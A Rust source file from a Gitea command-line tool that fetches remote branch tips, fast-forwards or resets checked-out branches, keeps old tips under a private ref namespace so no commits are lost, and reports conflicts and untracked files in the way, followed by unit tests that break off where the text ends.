//! git refusing to move the work tree over files it would lose: one error for every command
//! that checks out or fast-forwards (`pr checkout`, `pr clean`, `pr backport`, `repo sync`).

use gitea_core::Result;
use gitea_core::context::git::{FetchSpec, GitCtx};

use crate::output::table::defang_line;

/// `git <args>` as a hint prints it: every argument quoted for a POSIX shell where it needs to be
/// ([`gitea_core::dry_run::shell_word`]), since a branch, a remote or a path is anybody's text and
/// the hint is meant to be copied and run. The one way a printed git command is built.
pub fn git_hint(args: &[&str]) -> String {
    let mut out = String::from("git");
    for arg in args {
        out.push(' ');
        out.push_str(&gitea_core::dry_run::shell_word(arg));
    }
    out
}

/// How many times [`fetch_ref_commit`] asks for a ref and fetches it before giving up on one
/// that keeps moving.
pub const FETCH_ATTEMPTS: usize = 3;

/// What [`fetch_ref_commit`] found on the remote.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RemoteCommit {
    /// The ref's commit, fetched and here.
    At(String),
    /// The remote has no such ref.
    NoRef,
    /// The ref moved between each `ls-remote` and its fetch, [`FETCH_ATTEMPTS`] times: it is
    /// being force-pushed.
    Moving,
}

impl RemoteCommit {
    /// The commit, `None` for no such ref, and a ref that kept moving as the usage error that
    /// says so.
    pub fn found(self, remote: &str, refname: &str) -> Result<Option<String>> {
        match self {
            Self::At(id) => Ok(Some(id)),
            Self::NoRef => Ok(None),
            Self::Moving => Err(gitea_core::error::usage(format!(
                "{refname} on {remote} moved while it was being fetched ({FETCH_ATTEMPTS} times); \
                 it may be being force-pushed, so run this again in a moment"
            ))),
        }
    }
}

/// The commit `remote` has for `refname`, as `ls-remote` names it, fetched into this clone and
/// checked to be here (`<id>^{commit}`), so a merge, reset or cherry-pick can use it by id. Not
/// `<remote>/<branch>`, which a single-branch clone or a narrowed fetch refspec never updates,
/// nor `FETCH_HEAD`, which a dry run's fetch does not write; and not a fetch by id, which Gitea's
/// `uploadpack.allowReachableSHA1InWant` (often off) would refuse.
///
/// A ref force-pushed between the `ls-remote` and the fetch leaves the advertised commit missing:
/// it is asked for again and fetched again, up to [`FETCH_ATTEMPTS`] times, then answered as
/// [`RemoteCommit::Moving`]. Every error (a refused login, the network, no such remote) is git's
/// own, returned as it is. The one way pr checkout, pr clean, pr backport and repo sync bring a
/// remote commit here.
pub fn fetch_ref_commit(
    git: &dyn GitCtx,
    remote: &str,
    refname: &str,
    quiet: bool,
) -> Result<RemoteCommit> {
    for _ in 0..FETCH_ATTEMPTS {
        let Some(tip) = git.ls_remote_ref(remote, refname)? else { return Ok(RemoteCommit::NoRef) };
        let spec = FetchSpec::new(remote).with_refspec(refname);
        git.fetch(&if quiet { spec.quiet() } else { spec })?;
        if git.rev_exists(&format!("{tip}^{{commit}}"))? {
            return Ok(RemoteCommit::At(tip));
        }
    }
    Ok(RemoteCommit::Moving)
}

/// [`fetch_ref_commit`] for the branch `branch`, a branch that kept moving refused. Shared by
/// `pr clean` (bringing the base up) and `repo sync`.
pub fn fetch_remote_tip(
    git: &dyn GitCtx,
    remote: &str,
    branch: &str,
    quiet: bool,
) -> Result<Option<String>> {
    let refname = format!("refs/heads/{branch}");
    fetch_ref_commit(git, remote, &refname, quiet)?.found(remote, &refname)
}

/// How [`fast_forward_to`] went.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Forwarded {
    /// The checked-out branch is at the target now (or was already).
    Done,
    /// git refused: the branch only lags, and uncommitted changes to tracked files are in the
    /// way.
    Uncommitted,
    /// git refused: the branch has commits the target does not.
    Diverged,
}

/// Fast-forward the checked-out `branch` to `target` (a commit id): `git merge --ff-only` first,
/// which carries edits to files the move does not touch, and only when git refuses, the reason
/// read from the history and the tree, so uncommitted changes are never called a divergence.
/// Untracked or ignored files in the way are [`in_the_way`]'s error. Shared by `pr checkout`
/// and `repo sync`.
///
/// A branch that only lags, with a clean tree, that git still would not move (an `index.lock`
/// left behind, a failing hook) is neither: git's own failure is returned as it came.
pub fn fast_forward_to(git: &dyn GitCtx, branch: &str, target: &str) -> Result<Forwarded> {
    gitea_core::context::git::refname::refuse_option("a revision to fast-forward to", target)?;
    let mut argv = vec!["merge", "--ff-only", "--no-overwrite-ignore"];
    argv.extend(git.end_of_options());
    argv.push(target);
    let out = git.try_run(&argv)?;
    if out.ok {
        // Moved: a conflict check git could not do is said as that, never as the move failing.
        return match refuse_conflicts_left(git, branch) {
            Ok(()) => Ok(Forwarded::Done),
            // Only git failing to say; anything else (Ctrl-C) as it came.
            Err(e) if matches!(e.kind(), gitea_core::ErrorKind::GitFailed { .. }) => {
                Err(unchecked_conflicts(branch, &e))
            }
            Err(e) => Err(e),
        };
    }
    let failure = || {
        gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: format!("git {}", argv.join(" ")),
            stderr: out.stderr.trim().to_owned(),
            status: out.code,
        })
    };
    if gitea_core::context::git::files_in_the_way(&out.stderr).is_some()
        || gitea_core::context::git::files_git_would_remove(&out.stderr).is_some()
        || gitea_core::context::git::dirs_git_would_empty(&out.stderr).is_some()
    {
        return in_the_way(git, Err(failure()), "fast-forward");
    }
    if !git.is_ancestor(&format!("refs/heads/{branch}"), target)? {
        return Ok(Forwarded::Diverged);
    }
    if !git.tracked_clean()? {
        return Ok(Forwarded::Uncommitted);
    }
    Err(failure())
}

/// What git said when it refused, on one line: its stderr for a failed git command (any URL in
/// it redacted), else the error's own words.
pub fn git_said(e: &gitea_core::Error) -> String {
    let said = match e.kind() {
        gitea_core::ErrorKind::GitFailed { stderr, .. } if !stderr.trim().is_empty() => {
            gitea_core::http::redact::urls_in_text(stderr).into_owned()
        }
        _ => e.to_string(),
    };
    said.lines().map(str::trim).filter(|l| !l.is_empty()).collect::<Vec<_>>().join(" ")
}

/// The error for `branch`, moved, whose conflicts [`refuse_conflicts_left`] could not check
/// (`why`): a work tree's state, unchecked (exit 1), with where to look.
fn unchecked_conflicts(branch: &str, why: &gitea_core::Error) -> gitea_core::Error {
    gitea_core::Error::new(gitea_core::ErrorKind::WorkTreeConflict {
        resource: Some(defang_line(&format!("branch {branch}"))),
        state: Some("unchecked for conflicts".to_owned()),
        found: defang_line(&format!(
            "{branch} was fast-forwarded, but git could not say whether the uncommitted changes \
             it put back (merge.autoStash) are in conflict ({}): look with `git status`",
            git_said(why)
        )),
    })
}

/// After a move git reported as done: the files left in conflict, if any. With
/// `merge.autoStash`, git stashes the uncommitted changes, moves, and puts them back, and when
/// they clash with what came in, it leaves them as conflicts, keeps the stash, and still exits 0.
/// That is not done: it is an error naming the files and where the changes are.
pub fn refuse_conflicts_left(git: &dyn GitCtx, branch: &str) -> Result<()> {
    // Unmerged, in `status --porcelain`'s two letters: either side `U`, or both added or deleted.
    // `-z`: each path as it is, NUL-ended, where a plain `--porcelain` quotes one with anything
    // unusual in it (`"\303\274.txt"`). No renames among unmerged entries, so no second path.
    let status = git.run(&["status", "--porcelain", "-z", "--untracked-files=no"])?.stdout;
    let files = unmerged_paths(&status);
    if files.is_empty() {
        return Ok(());
    }
    // Done, but in conflict: the state it left refuses to be called done (exit 1), which is no
    // fault of the command line (a usage error's 2).
    Err(gitea_core::Error::new(gitea_core::ErrorKind::WorkTreeConflict {
        resource: Some(defang_line(&format!("branch {branch}"))),
        state: Some("in conflict".to_owned()),
        found: defang_line(&format!(
            "{branch} was moved, but the uncommitted changes git put back afterwards \
         (merge.autoStash) clash with it, and are now conflicts in {}; they are kept in \
         `git stash list` too. Resolve them and `git stash drop`; or put the branch back where it \
         was with `git reset --hard ORIG_HEAD` and `git stash pop` to have them back as they \
         were",
            files.join(", ")
        )),
    }))
}

/// Refuse `doing` (a checkout, a sync) in a work tree git has an operation stopped half-way in:
/// a rebase, `git am`, a merge, a cherry-pick, a revert or a bisect, which moving the branch or
/// `HEAD` breaks, and which a stash (the usual advice over changes) throws away. Names it, how to
/// finish or abort it, and `instead`, another way that leaves the work tree alone.
pub fn refuse_mid_operation(git: &dyn GitCtx, doing: &str, instead: Option<&str>) -> Result<()> {
    let Some(op) = git.operation_in_progress()? else { return Ok(()) };
    let instead = instead.map(|i| format!(", or {i}")).unwrap_or_default();
    Err(super::usage(format!(
        "this work tree is in the middle of {}, which {doing} would break; finish it or give it \
         up first ({}){instead}",
        op.noun(),
        op.way_out()
    )))
}

/// The unmerged paths in `status --porcelain -z`'s output: either side `U`, or both added or
/// deleted. A rename's or a copy's record (`R`, `C`) is followed by a field of its own, the path
/// it came from, which is skipped rather than read as a record.
fn unmerged_paths(status: &str) -> Vec<&str> {
    let mut fields = status.split('\0');
    let mut paths = Vec::new();
    while let Some(record) = fields.next() {
        let code = record.get(..2).unwrap_or_default();
        if code.contains(['R', 'C']) {
            fields.next();
            continue;
        }
        if matches!(code, "DD" | "AU" | "UD" | "UA" | "DU" | "AA" | "UU")
            && let Some(path) = record.get(3..)
        {
            paths.push(path);
        }
    }
    paths
}

/// The commits `branch`, at `old`, has that nothing else holds (not `tip`, nor anything in
/// [`HELD_ELSEWHERE`]), newest first: what moving it to `tip`
/// by force would lose for good. Kept on another branch (`git branch NAME`), a commit is not lost.
pub fn unpushed(
    git: &dyn GitCtx,
    branch: &str,
    old: &str,
    tip: &str,
) -> Result<Vec<(String, String)>> {
    // `--exclude` before `--branches` matches the name `--branches` lists, without `refs/heads/`.
    let not_itself = format!("--exclude={branch}");
    let mut held = vec![tip, &not_itself];
    held.extend(HELD_ELSEWHERE);
    git.commits_only_in(old, &held)
}

/// Where `-f` sets aside a branch's old tip before moving it ([`set_aside`]).
pub const KEPT: &str = "refs/gea/kept";

/// What holds a commit besides the ref being moved, as `rev-list` takes it: a branch, a tag, a
/// remote-tracking branch, a `pr checkout --detach` record of a pull request's head
/// (`refs/gea/pr/*`), or a tip `-f` set aside ([`KEPT`]). One list, so a detached checkout and a
/// forced reset agree on what is lost.
pub const HELD_ELSEWHERE: [&str; 5] =
    ["--branches", "--tags", "--remotes", "--glob=refs/gea/pr/*", "--glob=refs/gea/kept/*"];

/// How many names [`set_aside`] tries before giving up on keeping a tip, and with it the reset.
const KEEP_ATTEMPTS: usize = 100;

/// The most of the escaped branch name a kept ref's name carries: a file name may be 255 bytes,
/// and the rest is the hash and the `@n` after it.
const KEPT_LEAF_MAX: usize = 180;

/// The `n`th name [`set_aside`] tries for `branch`'s old tip: one path component under [`KEPT`],
/// so no two branches' can be a ref and a directory of each other (`/` as `%2F`, `@` as `%40`,
/// and `%` as `%25` so those stay undone), and from the second on, `@n`, which no escaped branch
/// name has. Longer than [`KEPT_LEAF_MAX`], it is cut there (never inside a character or an
/// escape) and followed by `%7E` and 8 hex digits of the whole name's SHA-256: an escaped `~`,
/// which no branch name has, so no other branch's name is ever the same.
fn kept_name(branch: &str, n: usize) -> String {
    let mut leaf = branch.replace('%', "%25").replace('/', "%2F").replace('@', "%40");
    if leaf.len() > KEPT_LEAF_MAX {
        let mut cut = KEPT_LEAF_MAX;
        while !leaf.is_char_boundary(cut) {
            cut -= 1;
        }
        // A `%` within the last two bytes begins an escape the cut would split.
        if let Some(at) = leaf[..cut].rfind('%')
            && at + 3 > cut
        {
            cut = at;
        }
        use sha2::Digest as _;
        let digest = sha2::Sha256::digest(branch.as_bytes());
        let hash: String = digest.iter().take(4).map(|b| format!("{b:02x}")).collect();
        leaf = format!("{}%7E{hash}", &leaf[..cut]);
    }
    if n == 1 { format!("{KEPT}/{leaf}") } else { format!("{KEPT}/{leaf}@{n}") }
}

/// A tip [`set_aside`] kept before a reset, settled by the reset's outcome ([`Kept::settle`]).
#[must_use = "settle it with the reset's outcome"]
pub struct Kept(Vec<KeptTip>);

struct KeptTip {
    branch: String,
    name: String,
    old: String,
    /// What only it has, newest first.
    commits: Vec<(String, String)>,
    /// Whether `commits` may be short: what only a tip moved on to had could not be read.
    unknown: bool,
}

impl KeptTip {
    /// That it was set aside, and where: how many, the old tip, and the `git branch` that has
    /// them back.
    fn note(&self) -> String {
        let (count, listed) = if self.unknown {
            let some = name_commits(&self.commits);
            let listed = if some.is_empty() {
                "which could not be read".to_owned()
            } else {
                format!("{some}, and more that could not be read")
            };
            ("an unknown number of".to_owned(), listed)
        } else {
            (self.commits.len().to_string(), name_commits(&self.commits))
        };
        defang_line(&format!(
            "set aside {count} commit(s) only {} had ({listed}), its old tip {}, as {}; get them \
             back with `{}`",
            self.branch,
            self.old,
            self.name,
            git_hint(&["branch", "NAME", &self.old])
        ))
    }
}

impl Kept {
    /// [`Kept::settle`] for a [`reset_checked_out`] of `branch`, read at `old`, onto `tip`. A
    /// commit made in the moment between the reset's check of HEAD and the checkout itself is
    /// what the checkout moved the branch from (`refs/heads/<branch>@{1}`): one past `old` has
    /// the kept ref moved to it (or one made for it, when `old` needed none), and one that is not
    /// (an amend or a rebase meanwhile) is set aside beside it, so it is kept and named too.
    /// With no reflog, `old` is all there is to go on.
    pub fn settle_checked_out(
        self,
        git: &dyn GitCtx,
        branch: &str,
        old: &str,
        tip: &str,
        reset: Reset,
    ) -> Result<()> {
        let Reset { ran, result: reset } = reset;
        // Moved, whatever git answered: done, or reported as failed after the branch left `old`
        // (a `post-checkout` hook that exits 1). A refusal that left it at `old`, or past it, and
        // a dry run's withheld reset, moved nothing.
        let moved_off = match &reset {
            // Refused before the checkout ran (the branch moved, HEAD unreadable): it moved
            // nothing, whatever the branch is at now.
            _ if !ran => false,
            Ok(()) => true,
            Err(e) if gitea_core::dry_run::withheld(e) => false,
            Err(_) => {
                let full = format!("refs/heads/{branch}");
                !git.ref_id(&full)
                    .ok()
                    .flatten()
                    .is_some_and(|now| now == old || git.is_ancestor(old, &now).unwrap_or(false))
            }
        };
        let mut kept = self;
        let stepped = match moved_off.then(|| moved_from(git, branch, old)).flatten() {
            Some(moved) => kept.moved_to(git, branch, old, &moved, tip),
            None => Ok(()),
        };
        // What is kept is said all the same; Ctrl-C while it was being kept is then the error.
        let settled = kept.settle(git, reset);
        stepped?;
        settled
    }

    /// These kept tips, with `moved` (what the branch was really reset from) kept too: past the
    /// one kept for `old`, that ref is moved on to it (only from where it was put); anything
    /// else (none kept, or an amend or rebase that left `old` behind) is set aside on its own,
    /// beside what was. Where neither will take, `moved` is said, and how to get it back: never
    /// dropped without a word.
    fn moved_to(
        &mut self,
        git: &dyn GitCtx,
        branch: &str,
        old: &str,
        moved: &str,
        tip: &str,
    ) -> Result<()> {
        let lost = || {
            super::warn(&defang_line(&format!(
                "{branch} was at {moved} when it was reset, not the tip read before; get it \
                 back with `{}`",
                git_hint(&["branch", "NAME", moved])
            )));
        };
        let cancelled =
            |e: &gitea_core::Error| matches!(e.kind(), gitea_core::ErrorKind::Cancelled);
        let past = match git.is_ancestor(old, moved) {
            Ok(past) => past,
            Err(e) if cancelled(&e) => return Err(e),
            Err(_) => false,
        };
        if let Some(kept) = self.0.iter_mut().find(|k| k.old == old).filter(|_| past) {
            // What only the commits past it have; unread, the count is said as unknown.
            let mut commits = match unpushed(git, branch, moved, tip) {
                Ok(commits) => commits,
                Err(e) if cancelled(&e) => return Err(e),
                Err(_) => {
                    kept.unknown = true;
                    Vec::new()
                }
            };
            match git.update_ref(&kept.name, moved, Some(&kept.old)) {
                Ok(()) => {}
                Err(e) if cancelled(&e) => return Err(e),
                Err(_) => {
                    lost();
                    return Ok(());
                }
            }
            commits.append(&mut kept.commits);
            kept.commits = commits;
            kept.old = moved.to_owned();
            return Ok(());
        }
        match set_aside(git, branch, moved, tip) {
            Ok(Kept(more)) => self.0.extend(more),
            Err(e) if cancelled(&e) => return Err(e),
            Err(_) => lost(),
        }
        Ok(())
    }

    /// After the reset: done, the note that the tip was set aside, and where. Failed, the kept
    /// ref is dropped quietly (only where it was put) while the branch still holds the old tip,
    /// at it or past it (a reset refused because it moved meanwhile): the commits are the
    /// branch's still. A reset git reported as failed after the branch moved off them (a
    /// `post-checkout` hook that exits 1) keeps it, and says so beside the failure. A dry run's
    /// withheld reset is its own answer.
    pub fn settle<T>(self, git: &dyn GitCtx, reset: Result<T>) -> Result<T> {
        match reset {
            Ok(done) => {
                for kept in &self.0 {
                    super::warn(&kept.note());
                }
                Ok(done)
            }
            Err(e) if gitea_core::dry_run::withheld(&e) => Err(e),
            Err(e) => {
                for kept in &self.0 {
                    let full = format!("refs/heads/{}", kept.branch);
                    let holds = git.ref_id(&full).ok().flatten().is_some_and(|now| {
                        now == kept.old || git.is_ancestor(&kept.old, &now).unwrap_or(false)
                    });
                    if holds {
                        let _ = git.try_run(&["update-ref", "-d", &kept.name, &kept.old]);
                    } else {
                        super::warn(&kept.note());
                    }
                }
                Err(e)
            }
        }
    }
}

/// What a checkout just moved the checked-out `branch` from (`refs/heads/<branch>@{1}`), when
/// that is not `old`, the tip read before it: a commit made in between, or an amend or a rebase.
/// `None` when it is `old`, or there is no reflog to say.
fn moved_from(git: &dyn GitCtx, branch: &str, old: &str) -> Option<String> {
    let spec = format!("refs/heads/{branch}@{{1}}");
    let out = git.try_run(&["rev-parse", "--verify", "--quiet", &spec]).ok()?;
    let moved = out.ok.then(|| out.stdout.trim().to_owned()).filter(|id| !id.is_empty())?;
    (moved != old).then_some(moved)
}

/// How [`reset_checked_out`] went: its outcome, and whether the checkout ran at all, so what
/// it moved the branch from is looked at only then ([`Kept::settle_checked_out`]).
#[must_use = "settle it, or take its result"]
pub struct Reset {
    /// The checkout was started: whatever it answered, it may have moved the branch.
    ran: bool,
    pub result: Result<()>,
}

/// Reset the checked-out `branch`, which was at `old` when it was read, with `reset` (a
/// `checkout -B`): only if HEAD is still there, so a commit made meanwhile is never reset away.
/// Files in the way are [`in_the_way`]'s error.
pub fn reset_checked_out(
    git: &dyn GitCtx,
    branch: &str,
    old: &str,
    reset: &gitea_core::context::git::Checkout,
) -> Reset {
    let not_run = |e| Reset { ran: false, result: Err(e) };
    let head = match git.try_run(&["rev-parse", "--verify", "--quiet", "HEAD"]) {
        Ok(head) => head.ok.then(|| head.stdout.trim().to_owned()),
        Err(e) => return not_run(e),
    };
    let on = match git.current_branch() {
        Ok(on) => on,
        Err(e) => return not_run(e),
    };
    if on.as_deref() != Some(branch) || head.as_deref() != Some(old) {
        return not_run(super::usage(defang_line(&format!(
            "not resetting {branch}: it moved while this ran (it was at {old}); run this again"
        ))));
    }
    Reset { ran: true, result: in_the_way(git, git.checkout(reset), "checkout") }
}

/// Before `-f` moves `branch` from `old` (its tip, as read by the caller, who resets only from
/// there) to `tip`: when it has commits nothing else holds ([`unpushed`]), a pull request's
/// author rebased and force-pushed, say, keep `old` under [`KEPT`] ([`kept_name`]: the first free
/// name, never over one there). The reset's outcome settles it ([`Kept::settle`]): done, it is
/// said on stderr (how many, the old tip, and the `git branch` that has them back); failed, it
/// is dropped. `-f` keeps its meaning, a reset, and nothing is lost: when no name will take it,
/// the reset is refused. In a dry run, the set-aside is described and the reset goes on to be
/// previewed. Shared by `repo sync -f` and `pr checkout -f`.
pub fn set_aside(git: &dyn GitCtx, branch: &str, old: &str, tip: &str) -> Result<Kept> {
    let only_here = unpushed(git, branch, old, tip)?;
    if only_here.is_empty() {
        return Ok(Kept(Vec::new()));
    }
    let old = old.to_owned();
    for n in 1..=KEEP_ATTEMPTS {
        let name = kept_name(branch, n);
        // Taken (by another tip): the next. Only that: any other failure (a name git will not
        // take, a file system that will not) fails every name alike, and is said at once.
        if git.ref_id(&name)?.is_some() {
            continue;
        }
        if !git.succeeds(&["check-ref-format", &name])? {
            return Err(super::usage(defang_line(&format!(
                "not resetting {branch}: git will not take {name} as the name to keep its old \
                 tip {old} under; keep it on a branch with `{}` and run this again",
                git_hint(&["branch", "NAME", &old])
            ))));
        }
        match git.update_ref(&name, &old, None) {
            Ok(()) => {
                let commits = only_here;
                let branch = branch.to_owned();
                return Ok(Kept(vec![KeptTip { branch, name, old, commits, unknown: false }]));
            }
            // A dry run: described, and the reset previewed next.
            Err(e) if gitea_core::dry_run::withheld(&e) => {
                super::warn(&defang_line(&format!(
                    "would set aside {} commit(s) only {branch} has ({}), its tip {old}, as {name}",
                    only_here.len(),
                    name_commits(&only_here)
                )));
                return Ok(Kept(Vec::new()));
            }
            // Taken meanwhile (another gea, refused by the create-only update): the next.
            Err(e) if taken(&e) => {}
            Err(e) => return Err(e),
        }
    }
    Err(super::usage(defang_line(&format!(
        "not resetting {branch}: every name to keep its old tip {old} under {KEPT}/ is taken; \
         keep it on a branch with `{}` and run this again",
        git_hint(&["branch", "NAME", &old])
    ))))
}

/// Whether `update-ref` failed because the ref was there already, or another git was writing
/// it: `reference already exists`, a lock file that `File exists`. Not a ref where the name's
/// directory would go (`'refs/gea/kept' exists; cannot create`), which no other name escapes.
fn taken(err: &gitea_core::Error) -> bool {
    matches!(err.kind(), gitea_core::ErrorKind::GitFailed { stderr, .. }
        if stderr.contains("reference already exists") || stderr.contains("File exists"))
}

/// How many tips [`set_aside`] keeps under [`KEPT`], and how to list and drop them, for `pr
/// clean` to say; `None` when there are none, or git cannot say.
pub fn kept_refs_note(git: &dyn GitCtx) -> Option<String> {
    let listed = git.stdout_of(&["for-each-ref", "--format=%(refname)", KEPT]).ok()?;
    let count = listed.lines().filter(|l| !l.trim().is_empty()).count();
    (count > 0).then(|| {
        format!(
            "{count} branch tip(s) `-f` set aside are kept under {KEPT}/: list them with `{}`, \
             and drop one no longer needed with `{}`",
            git_hint(&["for-each-ref", &format!("{KEPT}/")]),
            git_hint(&["update-ref", "-d", "REF"])
        )
    })
}

/// `commits`, newest first, as a list a message can carry: each one's short id and subject, the
/// first ten of them.
pub fn name_commits(commits: &[(String, String)]) -> String {
    let listed: Vec<String> = commits
        .iter()
        .take(10)
        .map(|(id, subject)| format!("{} {subject}", &id[..id.len().min(12)]))
        .collect();
    let more = commits.len().saturating_sub(listed.len());
    let more = if more > 0 { format!(" and {more} more") } else { String::new() };
    defang_line(&format!("{}{more}", listed.join("; ")))
}

/// `moved`, with git's refusal to overwrite untracked or ignored files (gea's checkouts and
/// fast-forwards run with `--no-overwrite-ignore`) as a usage error that names them and says
/// what to do. `what` is git's word for the move: `checkout`, `fast-forward`. Any other
/// failure is returned as it was.
///
/// Files git would *remove* instead (a tracked directory going where an untracked file sits) are
/// said as such: the {what} would remove them; so are those in a directory it would replace,
/// read in `git` ([`Blocked::of_in`]).
pub fn in_the_way<T>(git: &dyn GitCtx, moved: Result<T>, what: &str) -> Result<T> {
    moved.map_err(|err| match Blocked::of_in(git, &err) {
        // Ctrl-C while the files were listed: that, not the refusal.
        Err(cancelled) => cancelled,
        Ok(Some(blocked)) => {
            let them = blocked.them();
            super::usage(format!(
                "the {what} would {}; move {them} aside (or delete {them}), then run the command \
                 again",
                blocked.said()
            ))
        }
        Ok(None) => err,
    })
}

/// The local files git refused a checkout or fast-forward over: untracked or ignored files it
/// would overwrite, untracked files it would remove, and the files in directories it would
/// replace. git names each kind under its own line and may refuse for several at once, so all
/// are kept: moving one kind aside would only meet the refusal over another.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Blocked {
    /// Untracked or ignored files the move would overwrite.
    pub overwrite: Vec<String>,
    /// Untracked files the move would remove.
    pub remove: Vec<String>,
    /// Untracked or ignored files in a directory the move would replace with a file (gea's
    /// moves run with `--no-overwrite-ignore`, so git keeps ignored ones too): the first
    /// [`SHOWN`] of them, which is all a message names, as a build directory can hold many.
    pub lose: Vec<String>,
    /// How many more there are past [`Blocked::lose`].
    pub lose_more: usize,
    /// Such directories whose files could not be listed, each as `dir/`.
    pub dirs: Vec<String>,
}

impl Blocked {
    /// The files `err` is git refusing over, or `None` when it is any other failure.
    pub fn of(err: &gitea_core::Error) -> Option<Self> {
        let overwrite = gitea_core::context::git::in_the_way(err).unwrap_or_default();
        let remove = gitea_core::context::git::removed_in_the_way(err).unwrap_or_default();
        let found = Self { overwrite, remove, ..Self::default() };
        (!found.overwrite.is_empty() || !found.remove.is_empty()).then_some(found)
    }

    /// [`Blocked::of`], and git refusing to replace directories over the files in them ("would
    /// lose untracked files in them"), which it names only by the directory: the untracked and
    /// ignored files there, listed in `git` (the directory, when they cannot be). Ctrl-C while
    /// they are listed is the error.
    pub fn of_in(git: &dyn GitCtx, err: &gitea_core::Error) -> Result<Option<Self>> {
        let found = Self::of(err);
        let Some(emptied) = gitea_core::context::git::emptied_in_the_way(err) else {
            return Ok(found);
        };
        // git may name several kinds at once: the directories' files join the rest.
        let mut blocked = found.unwrap_or_default();
        for dir in &emptied {
            let top = format!(":(top,literal){dir}");
            // `--others` without an exclude: the ignored files as well as the untracked.
            let argv = ["ls-files", "--others", "--full-name", "-z", "--", &top];
            // Read as git wrote it: `-z` ends each name with a NUL, and a name may end in a
            // space, which a trimmed reading would cut.
            let listed = match git.run(&argv) {
                Ok(out) => out.stdout,
                Err(e) if matches!(e.kind(), gitea_core::ErrorKind::Cancelled) => return Err(e),
                Err(_) => String::new(),
            };
            // `ls-files` names each path once, and each directory's are its own: only counted
            // past the few a message shows.
            let mut any = false;
            for file in listed.split('\0').filter(|f| !f.is_empty()) {
                any = true;
                if blocked.lose.len() < SHOWN {
                    blocked.lose.push(file.to_owned());
                } else {
                    blocked.lose_more += 1;
                }
            }
            if !any {
                blocked.dirs.push(format!("{dir}/"));
            }
        }
        Ok(Some(blocked))
    }

    /// What the move would do to them: "overwrite 1 untracked or ignored file you have locally:
    /// a, and remove 1 untracked file you have locally: b", at most five of each named.
    pub fn said(&self) -> String {
        let kinds = [
            (&self.overwrite[..], 0, "overwrite", "untracked or ignored"),
            (&self.remove[..], 0, "remove", "untracked"),
            (&self.lose[..], self.lose_more, "remove", "untracked or ignored"),
        ];
        let mut said: Vec<String> = kinds
            .into_iter()
            .filter(|(paths, ..)| !paths.is_empty())
            .map(|(paths, more, does, which)| refused_as(paths, more, does, which))
            .collect();
        if !self.dirs.is_empty() {
            let dirs: Vec<String> = self.dirs.iter().map(|d| defang_line(d)).collect();
            said.push(format!("remove the files you have locally in {}", dirs.join(", ")));
        }
        said.join(", and ")
    }

    /// `it` for one file, `them` for several.
    pub fn them(&self) -> &'static str {
        let files = self.overwrite.len() + self.remove.len() + self.lose.len() + self.lose_more;
        if files == 1 && self.dirs.is_empty() { "it" } else { "them" }
    }
}

/// How many files of each kind [`Blocked::said`] names.
const SHOWN: usize = 5;

/// "overwrite 2 untracked or ignored files you have locally: a, b", at most [`SHOWN`] named,
/// of `paths` and `more` past them.
fn refused_as(paths: &[String], more: usize, does: &str, which: &str) -> String {
    let mut list: Vec<String> = paths.iter().take(SHOWN).map(|p| defang_line(p)).collect();
    let total = paths.len() + more;
    if total > list.len() {
        list.push(format!("and {} more", total - list.len()));
    }
    let s = if total == 1 { "" } else { "s" };
    format!("{does} {total} {which} file{s} you have locally: {}", list.join(", "))
}

#[cfg(test)]
mod tests {
    /// Bug this prevents: a rename's second field (the path it came from) read as a record of
    /// its own, so a renamed-from path that looked like a conflict (`UU x`) was named as one.
    #[test]
    fn a_renames_source_path_is_not_a_record() {
        assert_eq!(super::unmerged_paths("R  new\0UU x\0UU real\0"), ["real"]);
        assert_eq!(super::unmerged_paths("C  copy\0AA y\0 M f\0AA both\0"), ["both"]);
        assert!(super::unmerged_paths("").is_empty());
    }

    use super::*;

    /// Bug this prevents: a fast-forward done whose conflict check (`git status`) then failed
    /// reported as git's failure, as if the branch had not moved. It moved, unchecked: said so,
    /// with where to look, as a work tree's state (exit 1).
    #[test]
    fn a_fast_forward_that_could_not_be_checked_says_it_moved() {
        use gitea_core::context::git::FakeGit;
        let git = FakeGit::repo().with_failing_status();
        let e = fast_forward_to(&git, "main", "abc").expect_err("unchecked");
        assert!(matches!(e.kind(), gitea_core::ErrorKind::WorkTreeConflict { .. }), "{e:?}");
        assert_eq!(e.exit_code(), 1);
        let shown = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(
            shown.contains("main was fast-forwarded") && shown.contains("git status"),
            "{shown}"
        );
        // Bug this prevents: only "Git command failed: git status" said, not why.
        assert!(shown.contains("unable to read the index"), "{shown}");
        // Bug this prevents: Ctrl-C during the check (exit 130) said as "unchecked for
        // conflicts" (exit 1). Only git failing to say is; anything else is as it came.
        let e = fast_forward_to(&FakeGit::repo().with_cancelled_status(), "main", "abc")
            .expect_err("cancelled");
        assert!(matches!(e.kind(), gitea_core::ErrorKind::Cancelled), "{e:?}");
        assert_eq!(e.exit_code(), 130);
    }

    /// A repository with `topic` checked out, one commit ahead of `main`, for the reset tests:
    /// the scratch directory, `main`'s commit and `topic`'s.
    fn topic_ahead() -> (tempfile::TempDir, String, String) {
        let repo = tempfile::tempdir().expect("a scratch directory");
        let sh = |args: &[&str]| sh_in(repo.path(), args);
        sh(&["init", "-q", "-b", "main"]);
        sh(&["commit", "-q", "--allow-empty", "-m", "base"]);
        let main = sh(&["rev-parse", "HEAD"]);
        sh(&["checkout", "-q", "-b", "topic"]);
        sh(&["commit", "-q", "--allow-empty", "-m", "only here"]);
        let topic = sh(&["rev-parse", "HEAD"]);
        (repo, main, topic)
    }

    fn sh_in(root: &std::path::Path, args: &[&str]) -> String {
        let mut git = gea_testenv::git();
        gitea_core::context::git::find_repository_from_dir(git.current_dir(root));
        let out = git
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .args(["-c", "user.name=t", "-c", "user.email=t@example.org"])
            .args(args)
            .output()
            .unwrap();
        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    }

    /// Bug this prevents: a reset git reported as failed after the branch had moved (a
    /// `post-checkout` hook that exits 1) dropping the kept tip, and with it the only ref to the
    /// commits. Dropped only while the branch is still where it was.
    #[test]
    fn a_reset_that_failed_after_moving_keeps_the_tip() {
        use gitea_core::context::git::{Checkout, GitCli};
        let (repo, main, topic) = topic_ahead();
